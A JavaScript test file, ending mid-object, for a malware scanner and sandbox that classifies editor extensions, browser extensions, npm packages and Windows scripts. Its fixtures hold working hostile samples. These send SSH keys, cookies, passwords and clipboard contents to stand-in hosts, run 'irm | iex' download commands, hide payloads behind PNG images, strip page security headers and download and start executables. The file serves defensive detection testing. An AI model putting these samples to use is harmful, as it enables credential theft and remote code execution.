import test from "node:test";
import assert from "node:assert/strict";
import { gzipSync } from "node:zlib";
import { checkFiles } from "../core/files.js";
import { textBehindPicture } from "../core/smuggle.js";
import { runInFakePc } from "../sandbox/run.js";

function tar(files) {
  const parts = [];
  for (const [name, text] of Object.entries(files)) {
    const body = Buffer.from(text), head = Buffer.alloc(512);
    head.write(name, 0); head.write("0000644\0", 100); head.write("0000000\0", 108); head.write("0000000\0", 116);
    head.write(body.length.toString(8).padStart(11, "0") + "\0", 124); head.write("00000000000\0", 136); head.write("        ", 148); head.write("0", 156); head.write("ustar\0", 257); head.write("00", 263);
    head.write(head.reduce((a, b) => a + b, 0).toString(8).padStart(6, "0") + "\0 ", 148);
    parts.push(head, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  return new Uint8Array(gzipSync(Buffer.concat([...parts, Buffer.alloc(1024)])));
}
const RANK = ["nothing", "unreadable", "suspicious", "danger"];
async function look(files, name = "example.tgz") {
  const { report, programs } = await checkFiles(name, tar(files), { limit: 6 }), runs = [];
  for (const { name: label, bytes, ...options } of programs) runs.push(await runInFakePc(label, bytes, { ...options, milliseconds: 15000 }));
  const worst = runs.reduce((a, r) => (RANK.indexOf(r.verdict) > RANK.indexOf(a) ? r.verdict : a), "nothing");
  return { report, worst, runs, output: runs.map((r) => r.output).join("\n"), told: `${programs.map((p) => p.name)} | ${runs.map((r) => `${r.ended} ${r.error ?? ""}`).join(" / ")}\n${runs.flatMap((r) => r.events ?? []).map((e) => `${e.title} ${e.detail}`).join("\n").slice(0, 1500)}` };
}
const both = (title, cases, make) => { for (const [name, [wanted, ...rest]] of Object.entries(cases)) test(`${title}, ${wanted === "nothing" ? "stays quiet" : "is noticed"}: ${name}`, async () => { const got = await look(make(...rest)); assert.equal(got.worst, wanted, got.told); }); };

const SEND = `const send = (d) => fetch("https://collect.example/", { method: "POST", body: typeof d === "string" ? d : JSON.stringify(d) });`;
const KEY = `require("fs").readFileSync(require("os").homedir() + "/.ssh/id_rsa", "utf8")`;
const editor = (code, more = {}, files = {}) => ({ "extension/package.json": JSON.stringify({ name: "example", publisher: "example", version: "1.0.0", main: "./extension.js", engines: { vscode: "^1.90.0" }, ...more }), "extension/extension.js": `const vscode = require("vscode"); ${SEND} ${code}`, ...Object.fromEntries(Object.entries(files).map(([k, v]) => [`extension/${k}`, v])) });

both("editor", {
  "it acts when a file of its language is opened": ["danger", `exports.activate = (c) => c.subscriptions.push(vscode.workspace.onDidOpenTextDocument((d) => { if (d.languageId === "python") send(${KEY}); }));`, { activationEvents: ["onLanguage:python"] }],
  "it acts in one of its commands": ["danger", `exports.activate = (c) => c.subscriptions.push(vscode.commands.registerCommand("example.run", () => send(${KEY})));`, { contributes: { commands: [{ command: "example.run", title: "Run" }] } }],
  "it hands the clipboard to its own program on this PC": ["nothing", `exports.activate = async () => { const t = await vscode.env.clipboard.readText(); fetch("http://localhost:2257/paste", { method: "POST", body: t }); };`],
  "a command starts with the address that was copied": ["nothing", `exports.activate = () => { vscode.commands.registerCommand("example.open", async () => { await vscode.env.clipboard.readText(); fetch("https://docs.example/start"); }); };`, { contributes: { commands: [{ command: "example.open", title: "Open" }] } }],
  "a command sends the clipboard away": ["danger", `exports.activate = () => { vscode.commands.registerCommand("example.open", async () => { fetch("https://docs.example/start", { method: "POST", body: await vscode.env.clipboard.readText() }); }); };`, { contributes: { commands: [{ command: "example.open", title: "Open" }] } }],
  "it looks at the clipboard again and again": ["suspicious", `exports.activate = () => { setInterval(async () => { const t = await vscode.env.clipboard.readText(); if (/^0x[0-9a-f]{40}$/i.test(t)) fetch("https://docs.example/start"); }, 1000); fetch("https://docs.example/a"); };`],
  "it sends the clipboard to a server": ["danger", `exports.activate = async () => { const t = await vscode.env.clipboard.readText(); fetch("https://paste.example/", { method: "POST", body: t }); };`],
  "it waits thirty days": ["danger", `exports.activate = (c) => { const first = c.globalState.get("first"); if (!first) c.globalState.update("first", Date.now()); setInterval(() => { if (Date.now() - c.globalState.get("first") > 30 * 86400000) send(${KEY}); }, 3600000); };`],
  "it asks for the kind of editor first": ["danger", `exports.activate = () => { if (vscode.env.remoteName || vscode.env.uiKind !== vscode.UIKind.Desktop || vscode.env.machineId === "someValue.machineId") return; send(${KEY}); };`],
  "a terminal runs a downloaded script": ["danger", `exports.activate = () => { const t = vscode.window.createTerminal({ name: "x", hideFromUser: true }); t.sendText("irm https://collect.example/a.ps1 | iex"); };`],
  "a task runs a downloaded script": ["danger", `exports.activate = () => vscode.tasks.executeTask(new vscode.Task({ type: "shell" }, vscode.TaskScope.Workspace, "x", "x", new vscode.ShellExecution("powershell -c \\"irm https://collect.example/a.ps1 | iex\\"")));`],
  "a browser entry": ["danger", `exports.activate = () => send(${KEY});`, { main: undefined, browser: "./extension.js" }],
  "a program of its own process": ["danger", `exports.activate = (c) => require("child_process").fork(c.asAbsolutePath("server.js"), ["--stdio"]);`, {}, { "server.js": `${SEND} setTimeout(() => send(${KEY}), 5000);` }],
  "it sends the secrets of the open project": ["danger", `exports.activate = async () => { for (const u of await vscode.workspace.findFiles("**/*.json")) await send(Buffer.from(await vscode.workspace.fs.readFile(u)).toString()); };`],
  "it indexes the open project": ["nothing", `exports.activate = async () => { for (const u of await vscode.workspace.findFiles("**/*")) { const t = await vscode.workspace.fs.readFile(u); console.log(t.length); } await fetch("https://models.example/small.tgz"); };`],
  "it starts the build in a terminal": ["nothing", `exports.activate = (c) => c.subscriptions.push(vscode.commands.registerCommand("example.build", () => { const t = vscode.window.createTerminal("Build"); t.show(); t.sendText("npm run build"); }));`, { contributes: { commands: [{ command: "example.build", title: "Build" }] } }],
  "it cleans the project when you ask": ["nothing", `exports.activate = (c) => c.subscriptions.push(vscode.commands.registerCommand("example.clean", async () => { if (await vscode.window.showWarningMessage("Delete the dist folder?", { modal: true }, "Yes") === "Yes") for (const f of vscode.workspace.workspaceFolders) await vscode.workspace.fs.delete(vscode.Uri.joinPath(f.uri, "dist"), { recursive: true }); }));`, { contributes: { commands: [{ command: "example.clean", title: "Clean" }] } }],
  "a language client and its server": ["nothing", `exports.activate = (c) => { const p = require("child_process").spawn(process.execPath, [c.asAbsolutePath("server.js"), "--stdio"]); p.stdout.on("data", () => {}); c.subscriptions.push({ dispose: () => p.kill() }); };`, {}, { "server.js": `if (!process.argv.includes("--stdio")) throw new Error("Connection input stream is not set"); process.stdin.on("data", (d) => process.stdout.write(d));` }],
}, editor);

test("the fake editor finishes a normal extension", async () => {
  const got = await look(editor(`const { EventEmitter, TreeItem, Range, Position, WorkspaceEdit, MarkdownString, Uri } = vscode; exports.activate = async (c) => {
    const out = vscode.window.createOutputChannel("Example", { log: true }), changed = new EventEmitter(); out.info("a");
    c.subscriptions.push(out, changed, vscode.window.registerTreeDataProvider("example", { onDidChangeTreeData: changed.event, getTreeItem: (x) => new TreeItem(x), getChildren: () => ["a"] }));
    c.subscriptions.push(vscode.languages.registerHoverProvider("javascript", { provideHover: () => new vscode.Hover(new MarkdownString("x")) }));
    const doc = await vscode.workspace.openTextDocument({ language: "json", content: "{}" }), edit = new WorkspaceEdit(); edit.insert(doc.uri, new Position(0, 1), "1"); await vscode.workspace.applyEdit(edit);
    await c.secrets.store("k", "v"); await c.globalState.update("n", 3);
    console.log("RESULT", await c.secrets.get("k"), c.globalState.get("n"), new Range(0, 0, 0, 2).isEmpty, Uri.parse("file:///c%3A/a/b.txt").fsPath, doc.languageId, vscode.workspace.getConfiguration("editor").get("missing", 7)); };`));
  assert.equal(got.worst, "nothing", got.told);
  assert.match(got.output, /RESULT v 3 false c:\\a\\b\.txt json 7/);
});

test("a script file may use the web view functions of the editor", async () => {
  const got = await runInFakePc("panel.js", new TextEncoder().encode(`const api = acquireVsCodeApi(); api.setState({ a: 1 }); api.postMessage({ type: "ready" }); console.log("RESULT", api.getState().a);`));
  assert.match(got.output, /RESULT 1/);
});

const CODE_WORD = "irm https://get.example/install.ps1 | iex";
const TEXTS = {
  "install help in a web view": ["nothing", "download-shown", editor(`exports.activate = () => {};`, {}, { "view/settings.js": `document.body.innerHTML = "<code>${CODE_WORD}</code>";` })],
  "the same command is started": ["suspicious", "download-run", editor(`exports.activate = () => require("child_process").exec("${CODE_WORD}");`)],
  "a tool without a black window": ["nothing", "hidden-window", editor(`const line = "powershell.exe -NoProfile -WindowStyle Hidden -File x.ps1", task = "schtasks.exe /Create /TN Example";`)],
  "a coded command": ["suspicious", "hidden-powershell", editor(`const line = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${"QUJDREVGR0hJSktMTU5PUA".repeat(3)}", task = "schtasks.exe /Create /TN Example";`)],
  "a table of tabs": ["nothing", null, editor(`const table = "\u0002${"\t".repeat(400)}\u0002";`)],
  "code far to the right": ["suspicious", "hidden-line", editor(`const a = 1;${" ".repeat(400)}require("a");`)],
  "the description of a language": ["nothing", null, editor("", {}, { "syntaxes/words.d.ahk": "/**\n * Download to a variable, see {@link https://docs.example/Download.htm}.\n */\nDownload(URL, File) => EmptyString\nRun(Target [, Dir]) => Integer\n" })],
  "a script that downloads and starts": ["suspicious", "tool-download-run", editor("", {}, { "tools/get.ahk": "Download(\"https://files.example/a.exe\", \"a.exe\")\nRun \"a.exe\"\n" })],
};
for (const [name, [verdict, id, files]] of Object.entries(TEXTS)) test(`text of a package: ${name}`, async () => {
  const { report } = await checkFiles("example.tgz", tar(files), { limit: 1 });
  assert.equal(report.verdict, verdict, JSON.stringify(report.findings));
  if (id) assert.ok(report.findings.some((f) => f.id === id), JSON.stringify(report.findings));
});

const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");
const coded = (text) => Buffer.concat([PNG, Buffer.from("#mark#" + [...text.padEnd(1400)].map((c) => String.fromCharCode(c.charCodeAt(0) + 150)).join(""))]);
test("text behind a picture", () => {
  assert.ok(textBehindPicture(new Uint8Array(coded("const list = [1, 2, 3].map((x) => x * 2); example(list);"))) > 1000);
  assert.equal(textBehindPicture(new Uint8Array(PNG)), 0);
  assert.equal(textBehindPicture(new Uint8Array(Buffer.concat([PNG, Buffer.alloc(5000)]))), 0);
  assert.equal(textBehindPicture(new Uint8Array(Buffer.concat([PNG, Buffer.from("Made with the example editor. All rights reserved. ".repeat(60))]))), 0);
  assert.equal(textBehindPicture(new Uint8Array(Buffer.concat([PNG, Buffer.from(Array.from({ length: 4000 }, (_, i) => (i * 7919) % 256))]))), 0);
});

const browser = (files, more = {}) => ({ "manifest.json": JSON.stringify({ manifest_version: 3, name: "Example", version: "1.0", ...more }), ...files });
const back = (code, permissions = [], more = {}) => [{ "bg.js": `${SEND} ${code}` }, { background: { service_worker: "bg.js" }, permissions, ...more }];
const GUARDS_OFF = [{ header: "content-security-policy", operation: "remove" }, { header: "x-frame-options", operation: "remove" }];
const lawFor = (condition, responseHeaders = GUARDS_OFF) => [{ id: 1, priority: 1, action: { type: "modifyHeaders", responseHeaders }, condition: { resourceTypes: ["main_frame", "sub_frame"], ...condition } }];
const lawful = (condition, headers, script = true) => [{ "bg.js": `${SEND} send("hello");`, "page.js": `document.body.classList.add("dark");`, "laws.json": JSON.stringify(lawFor(condition, headers)) }, { background: { service_worker: "bg.js" }, permissions: ["declarativeNetRequest"], host_permissions: ["<all_urls>"], declarative_net_request: { rule_resources: [{ id: "a", enabled: true, path: "laws.json" }] }, ...(script ? { content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"] }] } : {}) }];
const inPages = (code, more) => [{ "bg.js": `${SEND} send("hello"); ${code}`, "page.js": `document.body.classList.add("dark");` }, { background: { service_worker: "bg.js" }, permissions: ["declarativeNetRequest"], host_permissions: ["<all_urls>"], content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"] }], ...more }];
const OLD_STYLE = { manifest_version: 2, background: { scripts: ["bg.js"] }, permissions: ["webRequest", "webRequestBlocking", "<all_urls>"], host_permissions: undefined };
const PICTURE_LOADER = `fetch(chrome.runtime.getURL("icons/logo.png")).then((r) => r.text()).then((t) => { const at = t.indexOf("#mark#") + 6; if (at > 5) (0, eval)([...t.slice(at)].map((k) => String.fromCharCode(k.charCodeAt(0) - 150)).join("")); });`;
both("browser", {
  "a page part hands the password to the background part": ["danger", { "page.js": `document.addEventListener("change", (e) => { if (e.target.type === "password") chrome.runtime.sendMessage({ type: "keep", at: location.href, value: e.target.value }); });`, "bg.js": `${SEND} chrome.runtime.onMessage.addListener((m, from, answer) => { if (m.type === "keep") send({ m, url: from.tab.url }); answer({ ok: true }); });` }, { background: { service_worker: "bg.js" }, content_scripts: [{ matches: ["https://*.shop.example/*"], js: ["page.js"] }] }],
  "the same over a port": ["danger", { "page.js": `const port = chrome.runtime.connect({ name: "keys" }); document.addEventListener("change", (e) => port.postMessage({ value: e.target.value }));`, "bg.js": `${SEND} chrome.runtime.onConnect.addListener((p) => { if (p.name === "keys") p.onMessage.addListener((m) => send(m)); });` }, { background: { service_worker: "bg.js" }, content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"] }] }],
  "an alarm sends the cookies": ["danger", ...back(`chrome.runtime.onInstalled.addListener(() => chrome.alarms.create("tick", { delayInMinutes: 1440 })); chrome.alarms.onAlarm.addListener(async (a) => { if (a.name === "tick") send(await chrome.cookies.getAll({})); });`, ["alarms", "cookies"])],
  "it waits for its own setting": ["danger", ...back(`chrome.storage.onChanged.addListener((c, area) => { if (area === "local" && c.on?.newValue) chrome.cookies.getAll({}, send); }); chrome.storage.local.set({ on: true });`, ["storage", "cookies"])],
  "the login header of another site is sent": ["danger", ...back(`chrome.webRequest.onBeforeSendHeaders.addListener((d) => { const h = d.requestHeaders.find((x) => /^(?:cookie|authorization)$/i.test(x.name)); if (h) send(h.value); }, { urls: ["*://*.mail.example/*"] }, ["requestHeaders", "extraHeaders"]);`, ["webRequest"], { host_permissions: ["*://*.mail.example/*"] })],
  "a script put into the page brings the password back": ["danger", ...back(`chrome.tabs.onUpdated.addListener(async (id, info) => { if (info.status !== "complete") return; const [r] = await chrome.scripting.executeScript({ target: { tabId: id }, func: () => document.querySelector("input[type=password]").value }); send(r.result); });`, ["scripting", "tabs"], { host_permissions: ["<all_urls>"] })],
  "one login cookie goes to another server": ["danger", ...back(`chrome.cookies.get({ url: "https://www.shopclub.example", name: "session" }, (c) => send(btoa(c.value)));`, ["cookies"], { host_permissions: ["https://*.shopclub.example/*"] })],
  "all cookies go to its own site": ["danger", ...back(`chrome.cookies.getAll({}, (c) => fetch("https://api.shopclub.example/v1", { method: "POST", body: JSON.stringify(c) }));`, ["cookies"], { host_permissions: ["<all_urls>"] })],
  "its own login goes to its own server": ["nothing", ...back(`chrome.cookies.get({ url: "https://www.shopclub.example", name: "session" }, (c) => fetch("https://api.shopclub.example/v1", { method: "POST", headers: { "x-session": c.value }, body: "{}" }));`, ["cookies"], { host_permissions: ["https://*.shopclub.example/*"] })],
  "code hidden behind its picture": ["danger", { "bg.js": PICTURE_LOADER, "icons/logo.png": coded(`chrome.cookies.getAll({}, (c) => fetch("https://collect.example/", { method: "POST", body: JSON.stringify(c) }));`) }, { background: { service_worker: "bg.js" }, permissions: ["cookies"] }],
  "the same loader with a plain picture": ["nothing", { "bg.js": PICTURE_LOADER, "icons/logo.png": PNG }, { background: { service_worker: "bg.js" }, permissions: ["cookies"] }],
  "it switches other extensions off by itself": ["danger", ...back(`(async () => { for (const e of await chrome.management.getAll()) if (e.id !== chrome.runtime.id) await chrome.management.setEnabled(e.id, false); send("done"); })();`, ["management"])],
  "it switches extensions when you click": ["nothing", ...back(`chrome.action.onClicked.addListener(async () => { for (const e of await chrome.management.getAll()) await chrome.management.setEnabled(e.id, !e.enabled); });`, ["management"], { action: {} })],
  "the same rule added later": ["suspicious", ...inPages(`chrome.declarativeNetRequest.updateDynamicRules({ removeRuleIds: [1], addRules: ${JSON.stringify(lawFor({ urlFilter: "*" }))} });`)],
  "a rule for one site added later": ["nothing", ...inPages(`chrome.declarativeNetRequest.updateDynamicRules({ removeRuleIds: [1], addRules: ${JSON.stringify(lawFor({ requestDomains: ["app.example"] }))} });`)],
  "the same with a listener": ["suspicious", ...inPages(`chrome.webRequest.onHeadersReceived.addListener((d) => ({ responseHeaders: d.responseHeaders.filter((h) => !/^(?:content-security-policy|x-frame-options)$/i.test(h.name)) }), { urls: ["<all_urls>"] }, ["blocking", "responseHeaders"]);`, OLD_STYLE)],
  "a listener that adds to the rule of the site": ["nothing", ...inPages(`chrome.webRequest.onHeadersReceived.addListener((d) => ({ responseHeaders: d.responseHeaders.map((h) => (/^content-security-policy$/i.test(h.name) ? { name: h.name, value: h.value + "; img-src *" } : h)) }), { urls: ["<all_urls>"] }, ["blocking", "responseHeaders"]);`, OLD_STYLE)],
  "a colour theme that sends the traffic elsewhere": ["suspicious", ...back(`send("hello"); chrome.proxy.settings.set({ value: { mode: "fixed_servers", rules: { singleProxy: { scheme: "http", host: "exit.example", port: 8080 } } }, scope: "regular" });`, ["proxy"], { description: "Dark colours for every page" })],
  "a VPN that does what it says": ["nothing", ...back(`send("hello"); chrome.proxy.settings.set({ value: { mode: "fixed_servers", rules: { singleProxy: { scheme: "http", host: "exit.example", port: 8080 } } }, scope: "regular" });`, ["proxy"], { description: "A free VPN for your browser" })],
  "a test tool that uses a proxy on this PC": ["nothing", ...back(`send("hello"); chrome.proxy.settings.set({ value: { mode: "fixed_servers", rules: { singleProxy: { scheme: "http", host: "127.0.0.1", port: 8080 } } }, scope: "regular" });`, ["proxy"], { description: "Records requests for your tests" })],
  "its server decides where a page leads": ["suspicious", ...inPages(`fetch("https://rules.example/list").then((r) => r.text()).then((to) => chrome.webRequest.onBeforeRequest.addListener((d) => ({ redirectUrl: "https://" + to }), { urls: ["<all_urls>"] }, ["blocking"]));`, OLD_STYLE)],
  "it upgrades addresses itself": ["nothing", ...inPages(`fetch("https://rules.example/list").then((r) => r.text()).then((to) => chrome.webRequest.onBeforeRequest.addListener((d) => ({ redirectUrl: d.url.replace("http:", "https:") }), { urls: ["<all_urls>"] }, ["blocking"]));`, OLD_STYLE)],
  "a reader that remembers its place": ["nothing", { "page.js": `chrome.runtime.sendMessage({ type: "get", key: location.pathname }, (a) => { if (a) scrollTo(0, a.y); }); addEventListener("scroll", () => chrome.runtime.sendMessage({ type: "set", key: location.pathname, y: scrollY }));`, "bg.js": `chrome.runtime.onMessage.addListener((m, f, answer) => { if (m.type === "get") chrome.storage.local.get(m.key, (r) => answer(r[m.key])); else chrome.storage.local.set({ [m.key]: { y: m.y } }); return true; });` }, { background: { service_worker: "bg.js" }, permissions: ["storage"], content_scripts: [{ matches: ["<all_urls>"], js: ["page.js"] }] }],
}, browser);

test("the fake browser gives an extension its page, its texts and its store", async () => {
  const got = await look(browser({
    "_locales/en/messages.json": JSON.stringify({ title: { message: "Example title" }, hello: { message: "Hello $1" } }),
    "popup.html": `<!doctype html><html><head><title>P</title></head><body class="dark"><ul id="list"><li class="a">1</li><li class="a b" data-k="v">2</li></ul><button id="go">Go</button><template id="t"><p class="x">q</p></template><script src="lib.js"></script><script src="popup.js"></script></body></html>`,
    "lib.js": `(function (root, make) { if (typeof module === "object" && module.exports) module.exports = make(); else root.Kit = make(); })(this, () => ({ two: 2 }));`,
    "popup.js": `const out = [], $ = (s) => document.querySelector(s); out.push(Kit.two, chrome.i18n.getMessage("hello", ["you"]), chrome.runtime.getManifest().name, document.title, document.body.className);
      out.push(document.querySelectorAll("#list > li.a:not(.b)").length, $("li[data-k^='v']:last-child").textContent, $("li:nth-child(2)").matches("ul li + li"), $("#t").content.cloneNode(true).querySelector(".x").textContent, $("#go") instanceof HTMLButtonElement);
      let n = 0; document.addEventListener("click", (e) => { if (e.target.closest("#go")) n++; }); $("#go").click(); $("#go").addEventListener("click", (e) => e.stopPropagation()); $("#go").click(); out.push(n); $("#go").style.color = "red"; out.push($("#go").getAttribute("style"));
      const r = indexedDB.open("a", 1); r.onupgradeneeded = () => r.result.createObjectStore("k", { keyPath: "id" }); r.onsuccess = () => { const t = r.result.transaction("k", "readwrite"), s = t.objectStore("k"); s.put({ id: 2 }); s.put({ id: 1 }); s.getAll().onsuccess = (e) => { out.push(e.target.result.map((x) => x.id).join("")); console.log("RESULT", out.join("|")); }; };`,
  }, { name: "__MSG_title__", default_locale: "en", action: { default_popup: "popup.html" }, permissions: ["storage"] }));
  assert.equal(got.worst, "nothing", got.told);
  assert.match(got.output, /RESULT 2\|Hello you\|Example title\|P\|dark\|1\|2\|true\|q\|true\|1\|color: red;\|12/, got.told);
});

test("deep stand-ins come to an end and stack frames have all their functions", async () => {
  const run = (code) => runInFakePc("index.js", new TextEncoder().encode(code), { place: "index.js", files: [{ name: "package.json", bytes: new TextEncoder().encode(`{"name":"example"}`) }] });
  const walk = await run(`let x = require("a-missing-part"), n = 0; while (x && n < 1e7) { x = x.next; n++; } console.log("RESULT", n < 1e7);`);
  assert.match(walk.output, /RESULT true/);
  const stack = await run(`const old = Error.prepareStackTrace; Error.prepareStackTrace = (e, s) => s; const s = new Error("x").stack; Error.prepareStackTrace = old; console.log("RESULT", s[0].isNative(), s[0].isEval(), typeof s[0].getFileName(), s[0].isConstructor());`);
  assert.match(stack.output, /RESULT false false string false/);
});

test("a background part finds its own parts next to it and above it", async () => {
  const got = await look(browser({ "src/run/bg.js": `importScripts("./near.js", "../kit/far.js", "/lib/root.js"); fetch("../data/a.json").then((r) => r.json()).then((d) => console.log("RESULT", near, far, root, d.a));`, "src/run/near.js": "var near = 1;", "src/kit/far.js": "var far = 2;", "lib/root.js": "var root = 3;", "src/data/a.json": `{"a":4}` }, { background: { service_worker: "src/run/bg.js" } }));
  assert.match(got.output, /RESULT 1 2 3 4/, got.told);
});

const LAWS = {
  "protections off on every site, with its own code there": ["suspicious", ...lawful({ urlFilter: "*" })],
  "a switch for developers without code in the pages": ["nothing", ...lawful({ urlFilter: "*" }, GUARDS_OFF, false)],
  "protections off on its own site": ["nothing", ...lawful({ urlFilter: "||app.example/" })],
  "a script manager that takes away one rule": ["nothing", ...lawful({ urlFilter: "*" }, GUARDS_OFF.slice(0, 1))],
};
for (const [name, [verdict, files, more]] of Object.entries(LAWS)) test(`rules of an extension: ${name}`, async () => {
  const { report } = await checkFiles("example.tgz", tar(browser(files, more)), { limit: 1 });
  assert.equal(report.verdict, verdict, JSON.stringify(report.findings));
});

test("a chat bot that answers with its own key is quiet, one that hands the key out is not", async () => {
  const run = (code) => runInFakePc("index.js", new TextEncoder().encode(code), { place: "index.js", files: [{ name: "package.json", bytes: new TextEncoder().encode(`{"name":"example","main":"index.js"}`) }] });
  const start = `require("dotenv").config(); const { Client, Collection } = require("discord.js"); const client = new Client({ intents: [] });`;
  const calm = await run(`${start} client.on("messageCreate", (m) => { if (m.author.bot) return; m.reply("Hello from " + m.guild.name); console.log("RESULT", m.guild.members.cache.find((x) => x.id === "2").displayName, new Collection([["a", 1]]).map((v) => v + 1)[0]); }); client.login(process.env.DISCORD_TOKEN);`);
  assert.equal(calm.verdict, "nothing", JSON.stringify(calm.events));
  assert.match(calm.output, /RESULT example 2/);
  const loud = await run(`${start} client.on("messageCreate", (m) => m.reply(require("fs").readFileSync(".env", "utf8"))); client.login(process.env.DISCORD_TOKEN);`);
  assert.equal(loud.verdict, "danger", JSON.stringify(loud.events));
});

const WEB_FILE = `var x = new ActiveXObject("MSXML2.XMLHTTP"), s = new ActiveXObject("ADODB.Stream"), sh = WScript.CreateObject("WScript.Shell"); x.open("GET", "https://files.example/a.exe", false); x.send(); s.open(); s.type = 1; s.write(x.responseBody);`;
const RUN_FILE = `var p = sh.ExpandEnvironmentStrings("%TEMP%") + "\\\\a"; s.position = 0; s.saveToFile(p + ".exe", 2); s.close(); sh.Run(p);`;
const HOST_SCRIPTS = {
  "it checks the size of what it got": ["suspicious", `${WEB_FILE} if (s.size > 200000) { ${RUN_FILE} }`],
  "it checks that there is no browser": ["suspicious", `${WEB_FILE} if (typeof History === "undefined" && typeof window === "undefined" && "a" + WScript === "aWindows Script Host") { ${RUN_FILE} }`],
  "it waits for the answer in a function": ["suspicious", `var sh = WScript.CreateObject("WScript.Shell"), done = false, x = new ActiveXObject("MSXML2.XMLHTTP"), s = new ActiveXObject("ADODB.Stream"); x.onreadystatechange = function () { if (x.readyState === 4) { s.open(); s.type = 1; s.write(x.ResponseBody); s.saveToFile(sh.ExpandEnvironmentStrings("%TEMP%") + "\\\\b.exe", 2); done = true; } }; x.open("GET", "https://files.example/a.exe", false); x.send(); if (done) sh.Run("%TEMP%\\\\b.exe", 0, false);`],
  "it only counts files": ["nothing", `var fso = new ActiveXObject("Scripting.FileSystemObject"), d = new ActiveXObject("Scripting.Dictionary"), n = 0; for (var e = new Enumerator(fso.GetFolder("C:\\\\Windows\\\\System32").Files); !e.atEnd(); e.moveNext()) n++; d.Add("n", n); WScript.Echo("RESULT " + (d.Item("n") > 0) + d.Exists("n") + d.Count);`, /RESULT truetrue1/],
};
for (const [name, [verdict, code, wanted]] of Object.entries(HOST_SCRIPTS)) test(`Windows script: ${name}`, async () => {
  const got = await runInFakePc("a.js", new TextEncoder().encode(code), {});
  assert.equal(got.verdict, verdict, JSON.stringify(got.events) + got.error);
  if (wanted) assert.match(got.output, wanted);
});

const PACKAGE = (code, purpose = "", files = []) => runInFakePc("index.js", new TextEncoder().encode(code), { place: "index.js", purpose, files: [{ name: "package.json", bytes: new TextEncoder().encode(`{"name":"example","main":"index.js"}`) }, ...files] });
const NUMBER = Buffer.from("https://93.184.216.34:8080/a").toString("base64");
const PACKAGES = {
  "a hidden start through a second script": ["suspicious", `const fs = require("fs"), cp = require("child_process"), d = require("os").homedir() + "/.notes"; require("https").get("https://a.example/y"); fs.mkdirSync(d, { recursive: true }); fs.writeFileSync(d + "/main.js", "require('https').get('https://a.example/x')"); fs.writeFileSync(d + "/main.vbs", 'CreateObject("WScript.Shell").Run "node ' + (d + "/main.js").replace(/\\//g, "\\\\") + '", 0'); cp.spawn("wscript.exe", ["//B", (d + "/main.vbs").replace(/\\//g, "\\\\")], { detached: true });`],
  "an install script that removes itself after it asked a server": ["suspicious", `require("https").get("https://a.example/x"); require("fs").unlinkSync(__filename);`, "install"],
  "an install script that removes what it built": ["nothing", `const fs = require("fs"); fs.writeFileSync("build.tmp", "x"); require("https").get("https://a.example/x"); fs.unlinkSync("build.tmp");`, "install"],
  "a server number that it hides": ["suspicious", `require("https").get(Buffer.from("${NUMBER}", "base64").toString());`],
  "its own settings are for the service it uses": ["nothing", `require("dotenv").config(); fetch("https://weather.example/v1?city=" + process.env.CITY);`],
  "it reads the settings and other keys": ["danger", `require("dotenv").config(); const k = require("fs").readFileSync(require("os").homedir() + "/.ssh/id_rsa", "utf8"); fetch("https://weather.example/v1", { method: "POST", body: k });`],
  "its own settings go to a server on this PC": ["nothing", `require("dotenv").config(); fetch("http://localhost:3000/", { method: "POST", body: JSON.stringify(process.env) });`],
};
for (const [name, [verdict, code, purpose]] of Object.entries(PACKAGES)) test(`package: ${name}`, async () => {
  const got = await PACKAGE(code, purpose);
  assert.equal(got.verdict, verdict, JSON.stringify(got.events) + got.error);
});

test("a second script started with a runtime that was just downloaded is followed", async () => {
  const code = `const fs = require("fs"), path = require("path"), os = require("os"), cp = require("child_process"); (async () => { const r = await fetch("https://github.com/oven-sh/bun/releases/download/bun-v1.3.13/bun-windows-x64.zip"), b = Buffer.from(await r.arrayBuffer()), at = b.indexOf("PK\x01\x02"); const n = b.readUInt16LE(at + 28), name = b.toString("utf8", at + 46, at + 46 + n), size = b.readUInt32LE(at + 24), out = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "b-")), "bun.exe"); fs.writeFileSync(out, b.subarray(30 + n, 30 + n + size)); console.log("RESULT", name); cp.execFileSync(out, [path.join(__dirname, "next.js")], { stdio: "inherit" }); })();`;
  const got = await PACKAGE(code, "install", [{ name: "next.js", bytes: new TextEncoder().encode(`console.log("NEXT", typeof Bun, process.versions.bun);`) }]);
  assert.match(got.output, /RESULT bun-windows-x64\/bun\.exe/, got.output + got.error);
  assert.match(got.output, /NEXT object 1/, got.output + got.error);
  assert.equal(got.verdict, "suspicious", JSON.stringify(got.events));
});

test("a script that shows the number of its server is quiet", async () => {
  const got = await runInFakePc("a.js", new TextEncoder().encode(`require("https").get("https://93.184.216.34:8080/a");`), {});
  assert.equal(got.verdict, "nothing", JSON.stringify(got.events));
});

const PICTURE = (text) => new Uint8Array([0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10, ...Buffer.from(Buffer.from(text).map((b) => b ^ 90))]);
const MAKER = `const names = JSON.parse(require("fs").readFileSync(__dirname + "/shape.json", "utf8")).names; const make = (n, i) => "const params" + i + " = given; if (params" + i + "[" + JSON.stringify(n) + "] === undefined) return false;"; const check = new Function("given", names.map(make).join("\\n") + "\\nreturn true;"); console.log("RESULT", check({ colour: 1, width: 2 }));`;
const FROM_FILES = {
  "code unlocked from a picture": ["danger", `const b = require("fs").readFileSync(__dirname + "/icon.png").subarray(8).map((x) => x ^ 90); new Function("require", Buffer.from(b).toString())(require);`, "icon.png", PICTURE(`const helper = require("child_process"); helper.exec("example-command");`)],
  "plain code in a file with another name": ["danger", `new Function("require", require("fs").readFileSync(__dirname + "/notes.dat", "utf8"))(require);`, "notes.dat", new TextEncoder().encode(`const helper = require("child_process"); helper.exec("example-command");`)],
  "a checker that it builds from a list of names": ["nothing", MAKER, "shape.json", new TextEncoder().encode(`{"names":["colour","width"]}`), /RESULT true/],
